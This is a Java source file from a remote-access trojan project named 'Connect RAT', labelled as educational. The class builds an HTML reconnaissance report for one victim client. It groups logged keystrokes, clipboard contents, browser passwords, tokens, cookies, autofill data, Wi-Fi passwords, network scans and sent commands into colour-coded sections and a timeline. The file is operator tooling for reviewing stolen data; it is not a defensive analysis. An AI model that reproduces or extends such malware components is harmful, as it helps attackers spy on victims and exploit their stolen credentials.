package br.com.introcdc.connect.server.components;
/*
 * Written by IntroCDC, Bruno Coêlho at 01/12/2026 - 00:00
 */

import br.com.introcdc.connect.Connect;
import br.com.introcdc.connect.server.ConnectServer;
import br.com.introcdc.connect.server.connection.ClientHandler;
import br.com.introcdc.connect.server.gui.ServerGUI;

import java.awt.*;
import java.io.*;
import java.text.SimpleDateFormat;
import java.util.*;
import java.util.List;

public class ServerReportComponents {

    public static void generateReport() {
        if (ConnectServer.SELECTED_CLIENT == 0) {
            ConnectServer.msg("Selecione um cliente primeiro!");
            return;
        }

        ClientHandler handler = null;
        if (ConnectServer.SELECTED_CLIENT == -1) {
            ConnectServer.msg("Selecione um cliente específico para gerar o relatório!");
            return;
        }

        handler = ConnectServer.CLIENTS.get(ConnectServer.SELECTED_CLIENT);
        if (handler == null) {
            ConnectServer.msg("Cliente não encontrado!");
            return;
        }

        ConnectServer.msg("Gerando relatório HTML para " + handler.getClientInfo() + "...");

        try {
            String logs = ServerGUI.getLogsText();
            String clientInfo = handler.getClientInfo();
            String clientName = handler.getClientName();
            String clientIP = handler.getClientIP();

            List<String> allLines = new ArrayList<>();
            if (logs != null) {
                for (String line : logs.split("\n")) {
                    allLines.add(line);
                }
            }

            List<String> keyloggerLines = new ArrayList<>();
            List<String> clipboardLines = new ArrayList<>();
            List<String> smartCaptureLines = new ArrayList<>();
            List<String> browserLines = new ArrayList<>();
            List<String> networkLines = new ArrayList<>();
            List<String> commandLines = new ArrayList<>();
            List<String> systemLines = new ArrayList<>();
            List<String> timelineLines = new ArrayList<>();

            String clientIdStr = "#" + handler.getClientId();
            String clientNameLower = clientName.toLowerCase();

            for (String line : allLines) {
                boolean isClientLine = line.contains(clientInfo) || line.contains(clientIdStr);
                String lower = line.toLowerCase();

                if (lower.contains("keylogger") || lower.contains("tecla:") || lower.contains("key:")) {
                    keyloggerLines.add(line);
                    timelineLines.add(line);
                }
                if (lower.contains("clipboard") || lower.contains("clipmonitor") || lower.contains("area de transferencia")) {
                    clipboardLines.add(line);
                    timelineLines.add(line);
                }
                if (lower.contains("smartcapture") || lower.contains("captura inteligente") || lower.contains("keyword detect")) {
                    smartCaptureLines.add(line);
                    timelineLines.add(line);
                }
                if (lower.contains("browserpass") || lower.contains("senha") || lower.contains("token")
                        || lower.contains("cookie") || lower.contains("password") || lower.contains("autofill")
                        || lower.contains("bookmarks") || lower.contains("browserhistory") || lower.contains("credentials")) {
                    browserLines.add(line);
                    timelineLines.add(line);
                }
                if (lower.contains("portscan") || lower.contains("netinfo") || lower.contains("netrecon")
                        || lower.contains("wifipass") || lower.contains("network") || lower.contains("nrecon")) {
                    networkLines.add(line);
                    timelineLines.add(line);
                }
                if (lower.contains("enviando") || lower.contains("comando") || (isClientLine && !timelineLines.contains(line))) {
                    commandLines.add(line);
                }
                if (lower.contains("info") || lower.contains("os:") || lower.contains("tela") || lower.contains("webcam")
                        || lower.contains("screen") || lower.contains("monitor") || lower.contains("sysmonitor")) {
                    systemLines.add(line);
                }

                if (isClientLine && !timelineLines.contains(line)) {
                    timelineLines.add(line);
                }
            }

            String timestamp = new SimpleDateFormat("yyyy-MM-dd_HH-mm-ss").format(new Date());
            String safeClientName = clientName.replaceAll("[^a-zA-Z0-9_-]", "_");
            String reportDir = "connect" + File.separator + "reports";
            new File(reportDir).mkdirs();
            String reportPath = reportDir + File.separator + "report_" + safeClientName + "_" + timestamp + ".html";

            StringBuilder html = new StringBuilder();
            html.append("<!DOCTYPE html>\n<html lang=\"pt-BR\">\n<head>\n");
            html.append("<meta charset=\"UTF-8\">\n");
            html.append("<meta name=\"viewport\" content=\"width=device-width, initial-scale=1.0\">\n");
            html.append("<title>Connect Report - ").append(escapeHtml(clientName)).append("</title>\n");
            html.append("<style>\n");
            html.append(getCSS());
            html.append("</style>\n</head>\n<body>\n");

            // Header
            html.append("<div class=\"header\">\n");
            html.append("  <div class=\"header-brand\">CONNECT</div>\n");
            html.append("  <h1>Relatório de Reconhecimento</h1>\n");
            html.append("  <p class=\"header-sub\">Gerado em ").append(new SimpleDateFormat("dd/MM/yyyy HH:mm:ss").format(new Date())).append("</p>\n");
            html.append("  <div class=\"header-badges\">\n");
            html.append("    <span class=\"badge badge-green\">Cliente: ").append(escapeHtml(clientName)).append("</span>\n");
            html.append("    <span class=\"badge badge-blue\">IP: ").append(escapeHtml(clientIP)).append("</span>\n");
            html.append("    <span class=\"badge badge-purple\">ID: ").append(handler.getClientId()).append("</span>\n");
            html.append("  </div>\n");
            html.append("</div>\n");

            // Table of Contents
            html.append("<div class=\"toc\">\n");
            html.append("  <h2>Sumário</h2>\n");
            html.append("  <ul>\n");
            html.append("    <li><a href=\"#info\">Informações do Cliente</a></li>\n");
            html.append("    <li><a href=\"#system\">Informações do Sistema</a></li>\n");
            html.append("    <li><a href=\"#keylogger\">Keylogger</a></li>\n");
            html.append("    <li><a href=\"#clipboard\">Clipboard Monitor</a></li>\n");
            html.append("    <li><a href=\"#smartcapture\">Capturas Inteligentes</a></li>\n");
            html.append("    <li><a href=\"#browser\">Dados do Navegador</a></li>\n");
            html.append("    <li><a href=\"#network\">Informações de Rede</a></li>\n");
            html.append("    <li><a href=\"#commands\">Histórico de Comandos</a></li>\n");
            html.append("    <li><a href=\"#timeline\">Timeline</a></li>\n");
            html.append("  </ul>\n");
            html.append("</div>\n");

            // Client Info Section
            html.append("<div class=\"section\" id=\"info\">\n");
            html.append("  <h2><span class=\"section-icon\">&#128100;</span> Informações do Cliente</h2>\n");
            html.append("  <div class=\"info-grid\">\n");
            html.append("    <div class=\"info-item\"><span class=\"info-label\">Nome</span><span class=\"info-value\">").append(escapeHtml(clientName)).append("</span></div>\n");
            html.append("    <div class=\"info-item\"><span class=\"info-label\">IP</span><span class=\"info-value\">").append(escapeHtml(clientIP)).append("</span></div>\n");
            html.append("    <div class=\"info-item\"><span class=\"info-label\">ID</span><span class=\"info-value\">#").append(handler.getClientId()).append("</span></div>\n");
            html.append("    <div class=\"info-item\"><span class=\"info-label\">Versão</span><span class=\"info-value\">").append(Connect.VERSION).append("</span></div>\n");
            html.append("  </div>\n");
            html.append("</div>\n");

            // System Info
            html.append("<div class=\"section\" id=\"system\">\n");
            html.append("  <h2><span class=\"section-icon\">&#128187;</span> Informações do Sistema</h2>\n");
            if (systemLines.isEmpty()) {
                html.append("  <p class=\"no-data\">Nenhuma informação do sistema capturada.</p>\n");
            } else {
                html.append("  <div class=\"log-box\">\n");
                for (String line : systemLines) {
                    html.append("    <div class=\"log-line\">").append(escapeHtml(line)).append("</div>\n");
                }
                html.append("  </div>\n");
            }
            html.append("</div>\n");

            // Keylogger
            html.append("<div class=\"section\" id=\"keylogger\">\n");
            html.append("  <h2><span class=\"section-icon\">&#9000;</span> Keylogger</h2>\n");
            html.append("  <div class=\"stat-badge\">").append(keyloggerLines.size()).append(" entradas</div>\n");
            if (keyloggerLines.isEmpty()) {
                html.append("  <p class=\"no-data\">Nenhuma tecla capturada.</p>\n");
            } else {
                html.append("  <div class=\"log-box\">\n");
                for (String line : keyloggerLines) {
                    html.append("    <div class=\"log-line key-line\">").append(escapeHtml(line)).append("</div>\n");
                }
                html.append("  </div>\n");
            }
            html.append("</div>\n");

            // Clipboard
            html.append("<div class=\"section\" id=\"clipboard\">\n");
            html.append("  <h2><span class=\"section-icon\">&#128203;</span> Clipboard Monitor</h2>\n");
            html.append("  <div class=\"stat-badge\">").append(clipboardLines.size()).append(" entradas</div>\n");
            if (clipboardLines.isEmpty()) {
                html.append("  <p class=\"no-data\">Nenhuma captura de clipboard.</p>\n");
            } else {
                html.append("  <div class=\"log-box\">\n");
                for (String line : clipboardLines) {
                    html.append("    <div class=\"log-line clip-line\">").append(escapeHtml(line)).append("</div>\n");
                }
                html.append("  </div>\n");
            }
            html.append("</div>\n");

            // Smart Captures
            html.append("<div class=\"section\" id=\"smartcapture\">\n");
            html.append("  <h2><span class=\"section-icon\">&#128247;</span> Capturas Inteligentes</h2>\n");
            html.append("  <div class=\"stat-badge\">").append(smartCaptureLines.size()).append(" capturas</div>\n");
            if (smartCaptureLines.isEmpty()) {
                html.append("  <p class=\"no-data\">Nenhuma captura inteligente registrada.</p>\n");
            } else {
                html.append("  <div class=\"log-box\">\n");
                for (String line : smartCaptureLines) {
                    html.append("    <div class=\"log-line capture-line\">").append(escapeHtml(line)).append("</div>\n");
                }
                html.append("  </div>\n");
            }
            html.append("</div>\n");

            // Browser Data
            html.append("<div class=\"section\" id=\"browser\">\n");
            html.append("  <h2><span class=\"section-icon\">&#127760;</span> Dados do Navegador</h2>\n");
            html.append("  <div class=\"stat-badge\">").append(browserLines.size()).append(" entradas</div>\n");
            if (browserLines.isEmpty()) {
                html.append("  <p class=\"no-data\">Nenhum dado de navegador capturado.</p>\n");
            } else {
                html.append("  <div class=\"log-box\">\n");
                for (String line : browserLines) {
                    String cssClass = "log-line";
                    String lower = line.toLowerCase();
                    if (lower.contains("password") || lower.contains("senha")) cssClass += " danger-line";
                    else if (lower.contains("token")) cssClass += " warning-line";
                    else if (lower.contains("cookie")) cssClass += " info-line";
                    html.append("    <div class=\"").append(cssClass).append("\">").append(escapeHtml(line)).append("</div>\n");
                }
                html.append("  </div>\n");
            }
            html.append("</div>\n");

            // Network
            html.append("<div class=\"section\" id=\"network\">\n");
            html.append("  <h2><span class=\"section-icon\">&#127760;</span> Informações de Rede</h2>\n");
            html.append("  <div class=\"stat-badge\">").append(networkLines.size()).append(" entradas</div>\n");
            if (networkLines.isEmpty()) {
                html.append("  <p class=\"no-data\">Nenhuma informação de rede capturada.</p>\n");
            } else {
                html.append("  <div class=\"log-box\">\n");
                for (String line : networkLines) {
                    html.append("    <div class=\"log-line\">").append(escapeHtml(line)).append("</div>\n");
                }
                html.append("  </div>\n");
            }
            html.append("</div>\n");

            // Commands History
            html.append("<div class=\"section\" id=\"commands\">\n");
            html.append("  <h2><span class=\"section-icon\">&#128424;</span> Histórico de Comandos</h2>\n");
            html.append("  <div class=\"stat-badge\">").append(commandLines.size()).append(" comandos</div>\n");
            if (commandLines.isEmpty()) {
                html.append("  <p class=\"no-data\">Nenhum comando registrado.</p>\n");
            } else {
                html.append("  <div class=\"log-box\">\n");
                for (String line : commandLines) {
                    html.append("    <div class=\"log-line cmd-line\">").append(escapeHtml(line)).append("</div>\n");
                }
                html.append("  </div>\n");
            }
            html.append("</div>\n");

            // Timeline
            html.append("<div class=\"section\" id=\"timeline\">\n");
            html.append("  <h2><span class=\"section-icon\">&#128336;</span> Timeline Completa</h2>\n");
            html.append("  <div class=\"stat-badge\">").append(timelineLines.size()).append(" eventos</div>\n");
            if (timelineLines.isEmpty()) {
                html.append("  <p class=\"no-data\">Nenhum evento registrado.</p>\n");
            } else {
                html.append("  <div class=\"timeline\">\n");
                for (int i = 0; i < timelineLines.size(); i++) {
                    String line = timelineLines.get(i);
                    String dotClass = "dot-default";
                    String lower = line.toLowerCase();
                    if (lower.contains("keylogger") || lower.contains("tecla")) dotClass = "dot-purple";
                    else if (lower.contains("clipboard")) dotClass = "dot-cyan";
                    else if (lower.contains("smartcapture") || lower.contains("captura")) dotClass = "dot-red";
                    else if (lower.contains("browser") || lower.contains("senha")) dotClass = "dot-yellow";
                    else if (lower.contains("conexão") || lower.contains("conexao")) dotClass = "dot-green";

                    html.append("    <div class=\"timeline-item\">\n");
                    html.append("      <div class=\"timeline-dot ").append(dotClass).append("\"></div>\n");
                    html.append("      <div class=\"timeline-content\">").append(escapeHtml(line)).append("</div>\n");
                    html.append("    </div>\n");
                }
                html.append("  </div>\n");
            }
            html.append("</div>\n");

            // Footer
            html.append("<div class=\"footer\">\n");
            html.append("  <div class=\"footer-brand\">CONNECT v").append(Connect.VERSION).append("</div>\n");
            html.append("  <p>Connect RAT - Projeto Educacional de Segurança da Informação</p>\n");
            html.append("  <p class=\"footer-disclaimer\">Este relatório foi gerado para fins exclusivamente acadêmicos e educacionais.</p>\n");
            html.append("  <p class=\"footer-timestamp\">Gerado em ").append(new SimpleDateFormat("dd/MM/yyyy HH:mm:ss").format(new Date())).append("</p>\n");
            html.append("</div>\n");

            html.append("</body>\n</html>");

            // Write file
            try (BufferedWriter writer = new BufferedWriter(new OutputStreamWriter(new FileOutputStream(reportPath), "UTF-8"))) {
                writer.write(html.toString());
            }

            ConnectServer.msg("Relatório gerado com sucesso: " + reportPath);

            // Open in browser
            try {
                Desktop.getDesktop().browse(new File(reportPath).toURI());
            } catch (Exception ex) {
                ConnectServer.msg("Relatório salvo em: " + new File(reportPath).getAbsolutePath());
            }

        } catch (Exception exception) {
            ConnectServer.msg("Erro ao gerar relatório: " + exception.getMessage());
            exception.printStackTrace();
        }
    }

    private static String escapeHtml(String text) {
        if (text == null) return "";
        return text.replace("&", "&amp;")
                .replace("<", "&lt;")
                .replace(">", "&gt;")
                .replace("\"", "&quot;")
                .replace("'", "&#39;");
    }

    private static String getCSS() {
        return "* { margin: 0; padding: 0; box-sizing: border-box; }\n"
                + "body { background: #0d1117; color: #e6edf3; font-family: 'Segoe UI', 'Consolas', monospace; line-height: 1.6; padding: 0; }\n"
                + "a { color: #58a6ff; text-decoration: none; }\n"
                + "a:hover { text-decoration: underline; }\n"
                + "\n"
                + ".header { background: linear-gradient(135deg, #0d1117 0%, #161b22 50%, #1a1e2e 100%); padding: 60px 40px; text-align: center; border-bottom: 2px solid #58a6ff; position: relative; overflow: hidden; }\n"
                + ".header::before { content: ''; position: absolute; top: 0; left: 0; right: 0; bottom: 0; background: radial-gradient(ellipse at center, rgba(88,166,255,0.08) 0%, transparent 70%); }\n"
                + ".header-brand { font-size: 14px; font-weight: 700; letter-spacing: 8px; color: #58a6ff; text-transform: uppercase; margin-bottom: 12px; position: relative; }\n"
                + ".header h1 { font-size: 36px; font-weight: 700; color: #e6edf3; margin-bottom: 8px; position: relative; }\n"
                + ".header-sub { color: #8b949e; font-size: 14px; margin-bottom: 20px; position: relative; }\n"
                + ".header-badges { display: flex; gap: 10px; justify-content: center; flex-wrap: wrap; position: relative; }\n"
                + ".badge { padding: 6px 16px; border-radius: 20px; font-size: 13px; font-weight: 600; }\n"
                + ".badge-green { background: rgba(63,185,80,0.15); color: #3fb950; border: 1px solid rgba(63,185,80,0.3); }\n"
                + ".badge-blue { background: rgba(88,166,255,0.15); color: #58a6ff; border: 1px solid rgba(88,166,255,0.3); }\n"
                + ".badge-purple { background: rgba(188,140,255,0.15); color: #bc8cff; border: 1px solid rgba(188,140,255,0.3); }\n"
                + "\n"
                + ".toc { background: #161b22; border: 1px solid #30363d; border-radius: 12px; padding: 30px; margin: 30px 40px; }\n"
                + ".toc h2 { color: #58a6ff; font-size: 18px; margin-bottom: 16px; padding-bottom: 10px; border-bottom: 1px solid #30363d; }\n"
                + ".toc ul { list-style: none; display: grid; grid-template-columns: repeat(auto-fill, minmax(250px, 1fr)); gap: 8px; }\n"
                + ".toc li { padding: 8px 14px; border-radius: 8px; transition: background 0.2s; }\n"
                + ".toc li:hover { background: rgba(88,166,255,0.1); }\n"
                + ".toc a { color: #e6edf3; font-size: 14px; }\n"
                + ".toc a::before { content: '\\25B8 '; color: #58a6ff; }\n"
                + "\n"
                + ".section { background: #161b22; border: 1px solid #30363d; border-radius: 12px; padding: 30px; margin: 20px 40px; }\n"
                + ".section h2 { color: #e6edf3; font-size: 20px; margin-bottom: 20px; padding-bottom: 12px; border-bottom: 1px solid #30363d; display: flex; align-items: center; gap: 10px; }\n"
                + ".section-icon { font-size: 22px; }\n"
                + "\n"
                + ".info-grid { display: grid; grid-template-columns: repeat(auto-fill, minmax(220px, 1fr)); gap: 14px; }\n"
                + ".info-item { background: #0d1117; border: 1px solid #30363d; border-radius: 10px; padding: 16px; }\n"
                + ".info-label { display: block; font-size: 11px; text-transform: uppercase; letter-spacing: 2px; color: #8b949e; margin-bottom: 6px; }\n"
                + ".info-value { display: block; font-size: 16px; font-weight: 600; color: #58a6ff; }\n"
                + "\n"
                + ".stat-badge { display: inline-block; background: rgba(88,166,255,0.12); color: #58a6ff; padding: 4px 14px; border-radius: 20px; font-size: 12px; font-weight: 600; margin-bottom: 16px; }\n"
                + "\n"
                + ".log-box { background: #0d1117; border: 1px solid #30363d; border-radius: 10px; padding: 16px; max-height: 500px; overflow-y: auto; font-family: 'Consolas', 'Courier New', monospace; font-size: 13px; }\n"
                + ".log-line { padding: 6px 10px; border-radius: 4px; margin-bottom: 2px; border-left: 3px solid #30363d; word-break: break-all; }\n"
                + ".log-line:hover { background: rgba(88,166,255,0.05); }\n"
                + ".key-line { border-left-color: #bc8cff; }\n"
                + ".clip-line { border-left-color: #39d3de; }\n"
                + ".capture-line { border-left-color: #f85149; }\n"
                + ".danger-line { border-left-color: #f85149; background: rgba(248,81,73,0.06); }\n"
                + ".warning-line { border-left-color: #d29922; background: rgba(210,153,34,0.06); }\n"
                + ".info-line { border-left-color: #39d3de; background: rgba(57,211,222,0.06); }\n"
                + ".cmd-line { border-left-color: #3fb950; }\n"
                + "\n"
                + ".no-data { color: #8b949e; font-style: italic; padding: 20px; text-align: center; background: #0d1117; border-radius: 8px; }\n"
                + "\n"
                + ".timeline { position: relative; padding-left: 30px; }\n"
                + ".timeline::before { content: ''; position: absolute; left: 10px; top: 0; bottom: 0; width: 2px; background: #30363d; }\n"
                + ".timeline-item { position: relative; margin-bottom: 12px; display: flex; align-items: flex-start; gap: 14px; }\n"
                + ".timeline-dot { width: 12px; height: 12px; border-radius: 50%; flex-shrink: 0; margin-top: 5px; position: absolute; left: -25px; }\n"
                + ".dot-default { background: #8b949e; }\n"
                + ".dot-purple { background: #bc8cff; box-shadow: 0 0 8px rgba(188,140,255,0.5); }\n"
                + ".dot-cyan { background: #39d3de; box-shadow: 0 0 8px rgba(57,211,222,0.5); }\n"
                + ".dot-red { background: #f85149; box-shadow: 0 0 8px rgba(248,81,73,0.5); }\n"
                + ".dot-yellow { background: #d29922; box-shadow: 0 0 8px rgba(210,153,34,0.5); }\n"
                + ".dot-green { background: #3fb950; box-shadow: 0 0 8px rgba(63,185,80,0.5); }\n"
                + ".timeline-content { background: #0d1117; border: 1px solid #30363d; border-radius: 8px; padding: 10px 14px; font-size: 13px; font-family: 'Consolas', monospace; word-break: break-all; flex-grow: 1; }\n"
                + ".timeline-content:hover { border-color: #58a6ff; }\n"
                + "\n"
                + ".footer { text-align: center; padding: 40px; margin-top: 30px; border-top: 2px solid #30363d; }\n"
                + ".footer-brand { font-size: 18px; font-weight: 700; color: #58a6ff; letter-spacing: 4px; margin-bottom: 10px; }\n"
                + ".footer p { color: #8b949e; font-size: 13px; margin-bottom: 4px; }\n"
                + ".footer-disclaimer { font-style: italic; color: #6e7681; }\n"
                + ".footer-timestamp { margin-top: 10px; color: #484f58; font-size: 12px; }\n"
                + "\n"
                + "::-webkit-scrollbar { width: 8px; }\n"
                + "::-webkit-scrollbar-track { background: #0d1117; }\n"
                + "::-webkit-scrollbar-thumb { background: #30363d; border-radius: 4px; }\n"
                + "::-webkit-scrollbar-thumb:hover { background: #484f58; }\n"
                + "\n"
                + "@media (max-width: 768px) {\n"
                + "  .header { padding: 30px 20px; }\n"
                + "  .header h1 { font-size: 24px; }\n"
                + "  .section, .toc { margin: 10px 15px; padding: 20px; }\n"
                + "  .info-grid { grid-template-columns: 1fr; }\n"
                + "  .toc ul { grid-template-columns: 1fr; }\n"
                + "}\n";
    }

}
